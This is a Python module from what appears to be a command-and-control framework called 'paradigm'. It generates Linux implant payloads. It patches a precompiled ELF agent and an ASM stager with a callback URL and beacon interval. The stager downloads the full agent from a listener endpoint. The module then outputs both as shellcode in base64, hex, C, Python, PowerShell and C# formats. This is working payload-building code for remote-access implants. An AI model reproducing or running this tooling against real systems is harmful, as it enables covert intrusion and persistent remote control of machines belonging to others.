#!/usr/bin/env python3
"""Linux shellcode stager — native ELF agent + ASM stager."""

import struct
from pathlib import Path

from paradigm.server.stagers.shellcode import (
    CONFIG_MARKER,
    TRANSPORT_HTTP,
    _format_shellcode,
)

_STAGERS_DIR = Path(__file__).resolve().parent
_BUILD_DIR = Path(__file__).resolve().parents[4] / "build"
_INSTALL_DIR = Path.home() / ".local" / "share" / "paradigm"


def _find_agent_elf(arch: str = "x64") -> Path:
    """Locate the pre-compiled Linux agent binary."""
    name = "agent_linux"
    # Check build/ dir first (dev), then installed location
    for d in [_BUILD_DIR, _INSTALL_DIR]:
        p = d / name
        if p.is_file():
            return p
    raise FileNotFoundError(
        f"Agent binary '{name}' not found. Run 'make agent_linux' to compile."
    )


def _patch_config(elf_bytes: bytes, url: str, sleep_ms: int) -> bytes:
    """Find the config marker in the binary and patch the config struct.

    Struct layout (packed):
        char     marker[16]   — "PARADIGM_CFG_V1\\0"
        uint32_t transport    — 0=HTTP (always for Linux)
        uint32_t sleep_ms
        char     url[512]     — null-terminated
    """
    idx = elf_bytes.find(CONFIG_MARKER)
    if idx == -1:
        raise ValueError("Config marker not found in agent binary")

    # Build patched config
    marker = CONFIG_MARKER  # 16 bytes
    transport_bytes = struct.pack("<I", TRANSPORT_HTTP)  # 4 bytes — always HTTP
    sleep_bytes = struct.pack("<I", sleep_ms)  # 4 bytes
    url_bytes = url.encode("utf-8")[:511].ljust(512, b"\x00")  # 512 bytes

    patched_config = marker + transport_bytes + sleep_bytes + url_bytes
    # Total: 16 + 4 + 4 + 512 = 536 bytes

    out = bytearray(elf_bytes)
    out[idx:idx + len(patched_config)] = patched_config
    return bytes(out)


def get_linux_shellcode(agent_ip, agent_port, use_tls=False, arch="x64"):
    """Return raw patched ELF bytes for HTTP transport.

    Unlike Windows, no donut wrapping is needed — the ELF binary is served
    directly.  use_tls is accepted for API compatibility but ignored (Linux
    agent is HTTP-only).
    """
    url = f"http://{agent_ip}:{agent_port}"

    elf_path = _find_agent_elf(arch)
    elf_bytes = elf_path.read_bytes()
    return _patch_config(elf_bytes, url, 2000)


def get_linux_stager(listener_info: dict, arch: str = "x64") -> bytes:
    """Return the small ASM stager for Linux, patched with config.

    The stager downloads the full ELF agent (stage 2) from the listener's
    /stage_linux endpoint at runtime.
    """
    stager_bin = _BUILD_DIR / "stager_linux.bin"
    if not stager_bin.is_file():
        stager_bin = _INSTALL_DIR / "stager_linux.bin"
    if not stager_bin.is_file():
        raise FileNotFoundError(
            "stager_linux.bin not found. Run 'nasm -f bin -o build/stager_linux.bin "
            "src/paradigm/server/stagers/stager_linux.asm' to assemble."
        )
    raw = stager_bin.read_bytes()

    host = listener_info.get("callback_host", "127.0.0.1")
    port = listener_info.get("callback_port", 80)
    url = f"http://{host}:{port}"

    return _patch_config(raw, url, 5000)


def compute_linux_shellcode_variants(listener_info: dict) -> dict:
    """Compute shellcode output variants for a listener. Called by the stager route."""
    arch = "x64"  # default; could be parameterized later

    host = listener_info.get("callback_host", "127.0.0.1")
    port = listener_info.get("callback_port", 80)
    url = f"http://{host}:{port}"

    sleep_ms = 2000

    # Find and patch binary
    elf_path = _find_agent_elf(arch)
    elf_bytes = elf_path.read_bytes()
    raw = _patch_config(elf_bytes, url, sleep_ms)

    # Format into variants (raw patched ELF, not donut-wrapped)
    formats = _format_shellcode(raw)

    result = {
        "listener": listener_info,
        "shellcode_base64": formats["base64"],
        "shellcode_hex": formats["hex"],
        "shellcode_c_array": formats["c_array"],
        "shellcode_python": formats["python"],
        "shellcode_powershell": formats["powershell"],
        "shellcode_csharp": formats["csharp"],
        "shellcode_size": len(raw),
        "shellcode_arch": arch,
    }

    # Also include the small ASM stager if available
    try:
        stager_raw = get_linux_stager(listener_info, arch)
        stager_formats = _format_shellcode(stager_raw)
        result["stager_base64"] = stager_formats["base64"]
        result["stager_hex"] = stager_formats["hex"]
        result["stager_c_array"] = stager_formats["c_array"]
        result["stager_python"] = stager_formats["python"]
        result["stager_powershell"] = stager_formats["powershell"]
        result["stager_csharp"] = stager_formats["csharp"]
        result["stager_size"] = len(stager_raw)
    except FileNotFoundError:
        pass

    return result
